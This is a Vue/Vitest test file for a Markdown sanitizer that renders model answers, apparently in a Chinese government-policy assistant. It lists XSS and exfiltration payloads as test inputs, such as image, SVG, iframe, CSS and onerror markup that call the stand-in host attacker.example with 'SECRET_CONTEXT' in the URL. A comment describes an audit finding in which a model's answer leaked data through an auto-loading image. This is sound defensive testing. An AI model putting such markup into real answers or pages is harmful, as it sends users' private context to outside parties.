import { mount } from '@vue/test-utils'
import { afterEach, describe, expect, it, vi } from 'vitest'

import MarkdownContent from '@/components/MarkdownContent.vue'
import { renderSafeMarkdown } from '@/utils/safeMarkdown'

describe('MarkdownContent', () => {
  afterEach(() => {
    vi.restoreAllMocks()
  })

  it('renders Markdown while removing executable HTML and unsafe URLs', () => {
    const wrapper = mount(MarkdownContent, {
      props: {
        content: '**可信内容**\n\n<script>alert(1)</script>\n\n[危险链接](javascript:alert(1))',
      },
    })

    expect(wrapper.html()).toContain('<strong>可信内容</strong>')
    expect(wrapper.html()).not.toContain('<script')
    expect(wrapper.html()).not.toContain('javascript:')
  })

  // Regression for the audit finding: a protocol-relative Markdown image in a
  // model answer was rendered as <img src="//attacker...">, which the browser
  // loads automatically (exfiltrating whatever the URL carries).
  it.each([
    '![s](//attacker.example/p.png?d=SECRET_CONTEXT)',
    '![s](https://attacker.example/p.png?d=SECRET_CONTEXT)',
    '<img src="//attacker.example/p.png?d=SECRET_CONTEXT">',
    '<img src=x onerror="fetch(\'//attacker.example\')">',
    '![s][r]\n\n[r]: //attacker.example/p.png',
    '<svg><image href="//attacker.example/p.png"/></svg>',
    '<picture><source srcset="//attacker.example/p.png"></picture>',
    '<video poster="//attacker.example/p.png"></video>',
    '<link rel="stylesheet" href="//attacker.example/s.css">',
    '<base href="//attacker.example/">',
    '<math><mi xlink:href="//attacker.example">x</mi></math>',
    '<p style="background:url(//attacker.example/p.png)">x</p>',
    '<table background="//attacker.example/p.png"><tr><td>x</td></tr></table>',
    '<iframe src="//attacker.example"></iframe>',
  ])('never emits a resource-loading element or attribute for %j', (content) => {
    const html = renderSafeMarkdown(content)
    expect(html).not.toMatch(/<(img|svg|image|picture|source|video|audio|link|base|math|iframe|style|script)\b/i)
    expect(html).not.toMatch(/\s(src|srcset|poster|background|style|xlink:href|onerror)=/i)
    expect(html).not.toContain('attacker.example')
  })

  it('keeps only allow-listed links clickable in model answers', () => {
    const html = renderSafeMarkdown(
      '[原文](https://www.sc.gov.cn/policy/1.html) [其他](https://attacker.example/x) [相对](//attacker.example/x) https://attacker.example/auto',
      ['https://www.sc.gov.cn/policy/1.html'],
    )
    const container = document.createElement('div')
    container.innerHTML = html
    const hrefs = Array.from(container.querySelectorAll('a')).map((anchor) => anchor.getAttribute('href'))
    expect(hrefs).toEqual(['https://www.sc.gov.cn/policy/1.html', null, null, null])
    expect(container.querySelector('a')?.getAttribute('rel')).toBe('noopener noreferrer nofollow')
  })

  it('keeps safe document links but drops relative and scriptable ones', () => {
    const container = document.createElement('div')
    container.innerHTML = renderSafeMarkdown(
      '[政策](https://other.gov.cn/x) [后台](/api/admin) [脚本](javascript:alert(1)) [片段](#a)',
    )
    const hrefs = Array.from(container.querySelectorAll('a')).map((anchor) => anchor.getAttribute('href'))
    expect(hrefs).toEqual(['https://other.gov.cn/x', null, null, '#a'])
  })

  it('preserves ordinary Markdown structure', () => {
    const html = renderSafeMarkdown('# 标题\n\n| a | b |\n|:-|-:|\n| 1 | 2 |\n\n1. 一\n2. 二\n\n> 引用\n\n`code`')
    for (const tag of ['<h1>', '<table>', '<td', '<ol>', '<li>', '<blockquote>', '<code>']) {
      expect(html).toContain(tag)
    }
  })

  it('opens allowed external links in a new isolated window and ignores blocked ones', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    const wrapper = mount(MarkdownContent, {
      props: {
        content: '[原文](https://www.sc.gov.cn/policy/1.html) [其他](https://attacker.example/x)',
        allowedLinks: ['https://www.sc.gov.cn/policy/1.html'],
      },
    })
    const anchors = wrapper.findAll('a')
    await anchors[0].trigger('click')
    await anchors[1].trigger('click')
    expect(open).toHaveBeenCalledTimes(1)
    expect(open).toHaveBeenCalledWith('https://www.sc.gov.cn/policy/1.html', '_blank', 'noopener,noreferrer')
  })
})
